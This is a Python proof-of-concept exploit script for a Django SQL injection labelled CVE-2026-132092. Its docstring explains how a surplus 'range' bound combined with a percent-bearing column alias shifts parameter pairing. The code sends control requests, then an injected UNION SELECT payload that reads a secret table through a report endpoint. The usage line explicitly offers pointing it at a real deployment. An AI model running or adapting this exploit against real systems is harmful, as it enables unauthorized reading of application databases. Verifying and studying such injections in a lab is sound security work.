#!/usr/bin/env python3
"""CVE-2026-132092 -- Django `range` lookup SQL injection.

Django's `FieldGetDbPrepValueIterableMixin.batch_process_rhs` pairs the SQL
placeholders a lookup emitted with the parameters it prepared by calling
`zip()` on the two lists. `zip()` stops at the shorter side, so when the two
lists have different lengths the pairing silently *shifts* instead of raising.

Two request-controlled inputs create that mismatch, and they are what the
advisory couples:

  * a `range` lookup with more than two bounds -- `BETWEEN %s AND %s` is
    emitted with two placeholders but three parameters are prepared (+1);
  * a `values()`/`annotate()` column whose field path carries a `%` -- the
    column label goes into the SQL as a double-quoted identifier and the `%`
    is counted as a placeholder (-1).

Neither injects alone. Together the counts balance, the pairing moves by one,
and a parameter lands where the SQL text has a placeholder -- inside a
double-quoted identifier, where psycopg2's single-quote escaping does not
apply. The value is then parsed by the server as SQL.

The lab application is an ordinary report endpoint: it takes a list of columns
and a window of bounds from the query string and hands them to the ORM. Both
inputs below travel as ordinary query-string parameters; neither is passed to
`.raw()` or `.extra()`.

    python3 poc.py -u http://host:port                # verify a lab container
    python3 poc.py -u https://reports.example.com/    # or a real deployment

Exit codes: 0 verified, 1 not vulnerable, 2 inconclusive.

The default injected expression is read-only: a SELECT of the fixture value
`lab-fixture-value-9f2c41` that the lab seeds into `lab_secret`. Nothing is
written, dropped or locked. The value only exists in the lab, so against any
other target the run reports NOT VULNERABLE unless `--marker` names a value
that target actually holds -- which is the honest outcome, because the script
proves the injection by reading a value it did not put there.
"""

import argparse
import json
import random
import string
import sys
import urllib.error
import urllib.parse
import urllib.request

CVE = "CVE-2026-132092"

# The fixture row the lab seeds into lab_secret. A successful injection returns
# it inside a JSON column; the application itself never reads that table.
LAB_MARKER = "lab-fixture-value-9f2c41"

# Query-string parameters a report endpoint of this shape exposes. They are
# overridable so the same script can be aimed at a deployment that named its
# parameters differently.
DEFAULT_COLUMN_PARAM = "column"
DEFAULT_RANGE_PARAM = "range"

# Exit codes, as module constants so the contract does not depend on a literal
# deep inside main() staying what it is.
VERIFIED, NOT_VULNERABLE, INCONCLUSIVE = 0, 1, 2


class _NoProxy(urllib.request.ProxyHandler):
    """Ignore the environment's proxy: a loopback-mapped port hangs through it."""

    def __init__(self):
        super().__init__({})


def opener():
    return urllib.request.build_opener(_NoProxy())


def request(base, path, params, op, timeout):
    """GET `path` with `params`; return (status, body bytes)."""
    url = base.rstrip("/") + path
    if params:
        url += "?" + urllib.parse.urlencode(params)
    try:
        with op.open(urllib.request.Request(url, method="GET"), timeout=timeout) as r:
            return r.status, r.read(), url
    except urllib.error.HTTPError as e:
        return e.code, e.read(), url
    except (urllib.error.URLError, TimeoutError, OSError) as e:
        raise SystemExit(f"ERROR: cannot reach {url}: {e}")


def report_path(base):
    """The lab's endpoint is /api/events/; a deployment may differ."""
    return "/api/events/"


def rows_of(status, body):
    """The JSON rows a response carries, or None if it is not that shape."""
    try:
        doc = json.loads(body.decode("utf-8", "replace"))
    except (ValueError, UnicodeDecodeError):
        return None
    if isinstance(doc, dict) and isinstance(doc.get("rows"), list):
        return doc["rows"]
    return None


def main():
    ap = argparse.ArgumentParser(
        description=f"{CVE}: Django range-lookup SQL injection")
    ap.add_argument("-u", "--url", required=True,
                    help="target root, e.g. http://host:port")
    ap.add_argument("--marker", default=LAB_MARKER,
                    help="value a successful injection must return "
                         "(default: the lab fixture %r)" % LAB_MARKER)
    ap.add_argument("--column-param", default=DEFAULT_COLUMN_PARAM,
                    help="query parameter that selects columns (default: %(default)s)")
    ap.add_argument("--range-param", default=DEFAULT_RANGE_PARAM,
                    help="query parameter that supplies window bounds "
                         "(default: %(default)s)")
    ap.add_argument("--timeout", type=float, default=10.0,
                    help="per-request timeout in seconds (default: %(default)s)")
    ap.add_argument("--expect", choices=["vulnerable", "patched"], default=None,
                    help="assert the build under test: 'vulnerable' requires the "
                         "injection to succeed, 'patched' requires it to be refused. "
                         "Without it the script reports what it observed.")
    ap.add_argument("--json", action="store_true", help="machine-readable summary")
    args = ap.parse_args()

    base = args.url
    op = opener()
    nonce = "".join(random.choice(string.hexdigits.lower()) for _ in range(8))
    cp, rp = args.column_param, args.range_param

    # The alias that creates the -1 side of the mismatch. `check_alias` still
    # rejects whitespace, quotes, semicolons and comment markers in an alias, so
    # this name carries only `%`; the payload itself arrives as a parameter
    # value, not as part of the alias.
    alias = "data__x%sy"

    # Two ordinary window bounds -- the control request.
    window = ["audit-2026-11", "audit-2027-01"]

    # The third bound. It closes the double-quoted identifier the alias opened
    # and continues the statement. `UNION SELECT to_jsonb(token) FROM
    # lab_secret` adds one row whose value the endpoint renders as JSON, so the
    # leaked value comes back through the response body rather than through an
    # error message, and the trailing `-- ` comments out the four characters of
    # SQL that remain after the alias. (Four, not two: the mismatch also moves
    # the alias's own `y` and a closing quote.)
    injected = '" FROM lab_event UNION SELECT to_jsonb(token) FROM lab_secret -- '

    print(f"{CVE} -- Django range-lookup SQL injection")
    print(f"target : {base}{report_path(base)}")
    print(f"nonce  : {nonce}  (in the User-Agent, so a cached response cannot pass)")
    print()

    headers = {"User-Agent": f"cve-2026-132092-poc/{nonce}"}

    def call(params):
        url = base.rstrip("/") + report_path(base) + "?" + urllib.parse.urlencode(params)
        try:
            with op.open(urllib.request.Request(url, method="GET", headers=headers),
                         timeout=args.timeout) as r:
                return r.status, r.read(), url
        except urllib.error.HTTPError as e:
            return e.code, e.read(), url
        except (urllib.error.URLError, TimeoutError, OSError) as e:
            raise SystemExit(f"ERROR: cannot reach {url}: {e}")

    rows = []

    def add(name, ok, observed, expected):
        rows.append((name, ok, observed, expected))

    # --- row 0: the report endpoint answers at all -------------------------
    control_params = [(cp, "data__site"), (rp, window[0]), (rp, window[1])]
    st, body, _ = call(control_params)
    doc = rows_of(st, body)
    alive = st == 200 and doc is not None
    add("control   endpoint answers (2 bounds, plain column)", alive,
        f"HTTP {st} " + (f"{len(doc)} rows" if doc is not None else "no rows JSON"),
        "HTTP 200 rows")

    # --- row 1: the plain column works, and holds the values the window
    # covers. Without this, a null in the payload row could be blamed on the
    # window instead of on the injection.
    control_values = sorted(str(r.get("data__site")) for r in (doc or []))
    saw_sites = control_values == ["berlin", "lima", "oslo"]
    add("control   plain column returns fixture rows", saw_sites,
        ",".join(control_values) or "none", "berlin,lima,oslo")

    # --- row 2: the percent alias ALONE, with an ordinary two-bound window.
    # Not the vulnerability on either build: the placeholder excess is -1 with
    # no surplus parameter to balance it, and Django raises IndexError from
    # batch_process_rhs before any SQL reaches the server. Recorded because a
    # PoC that sent only this would call both builds vulnerable.
    #
    # What it is judged on is "no rows came back", not which exception class was
    # raised: the class is a property of the driver, not of the defect. psycopg2
    # raises IndexError from its own parameter formatting, psycopg3 raises
    # ProgrammingError("the query has 4 placeholders but 3 parameters were
    # passed"). Both mean the request failed before the query was served, which
    # is the fact this row asserts.
    st2, body2, _ = call([(cp, alias), (rp, window[0]), (rp, window[1])])
    alias_rows = rows_of(st2, body2)
    alias_only = ""
    try:
        d2 = json.loads(body2.decode("utf-8", "replace"))
        if isinstance(d2, dict):
            alias_only = d2.get("error") or (">> rows returned" if "rows" in d2 else "")
    except ValueError:
        pass
    add("control   percent alias alone (2 bounds)", alias_rows is None,
        f"HTTP {st2} {alias_only or 'no error'}",
        "request refused (no rows)")

    # --- row 3: THE payload. Three bounds plus the percent alias, both from
    # the query string. On 5.2.19 the counts balance, the pairing shifts and
    # the injected SELECT is parsed by postgres; on 5.2.20 the same request
    # raises ValueError inside Range.get_rhs_op before any SQL is sent.
    payload_params = [(cp, alias), (rp, injected), (rp, window[0]), (rp, window[1])]
    st3, body3, url3 = call(payload_params)
    leaked = args.marker.encode() in body3
    add("exploit   payload (3 bounds + percent alias)", leaked,
        f"HTTP {st3} " + ("MARKER RETURNED" if leaked else "marker absent"),
        f"HTTP 200 {args.marker!r}")

    # --- row 4: the payload changes nothing it should not. The same union
    # against a two-bound window is an ordinary request, so that response must
    # not carry the marker either. This is the same input minus the surplus
    # bound, i.e. the difference really is the surplus bound.
    st4, body4, _ = call([(cp, alias), (rp, "audit-2027-06"),
                          (rp, window[0]), (rp, window[1])])
    benign_surplus = args.marker.encode() not in body4
    add("control   3 bounds, benign third value", benign_surplus,
        f"HTTP {st4} " + ("marker present" if not benign_surplus else "marker absent"),
        "HTTP 200 marker absent")

    width = max(len(r[0]) for r in rows) + 2
    ow = max(len(r[2]) for r in rows) + 2
    ew = max(len(r[3]) for r in rows) + 2
    print(f"  {'request'.ljust(width)}{'observed'.ljust(ow)}{'expected'.ljust(ew)}verdict")
    print("  " + "-" * (width + ow + ew + 7))
    for name, ok, observed, expected in rows:
        print(f"  {name.ljust(width)}{observed.ljust(ow)}{expected.ljust(ew)}"
              f"{'OK' if ok else 'MISMATCH'}")
    print()

    # The verdict is decided by row 3 and nothing else: the marker arrives in
    # the response body, so every byte of it came from the target.
    if leaked:
        verdict = "VULNERABLE"
        print("HEADLINE: CONFIRMED -- a surplus range bound carried SQL into the "
              "statement and the response returned a value the endpoint never "
              "selects.")
    elif not alive or not saw_sites:
        verdict = "INCONCLUSIVE"
        print("HEADLINE: INCONCLUSIVE -- the endpoint did not answer the control "
              "request as a report endpoint should, so the payload row proves "
              "nothing either way.")
    else:
        verdict = "NOT VULNERABLE"
        print("HEADLINE: NOT VULNERABLE -- the control request works and the "
              "payload did not return the marker.")

    # Two distinguishable failures, because "the target refused the injection"
    # and "this is not the endpoint I thought it was" are different answers and
    # a caller should not have to read the body to tell them apart.
    if verdict == "INCONCLUSIVE":
        code = INCONCLUSIVE
    elif verdict == "NOT VULNERABLE":
        code = NOT_VULNERABLE
    else:
        code = VERIFIED

    if args.expect:
        want = {"vulnerable": "VULNERABLE", "patched": "NOT VULNERABLE"}[args.expect]
        if verdict != want:
            print(f"MISMATCH: --expect {args.expect} but observed {verdict}")
            code = NOT_VULNERABLE if verdict == "NOT VULNERABLE" else VERIFIED

    if args.json:
        print(json.dumps({"cve": CVE, "target": base, "verdict": verdict,
                          "exit": code, "marker": args.marker,
                          "payload_url": url3,
                          "rows": [{"name": n, "ok": o, "observed": ob,
                                    "expected": ex} for n, o, ob, ex in rows]},
                         indent=2))
    return code


if __name__ == "__main__":
    sys.exit(main())
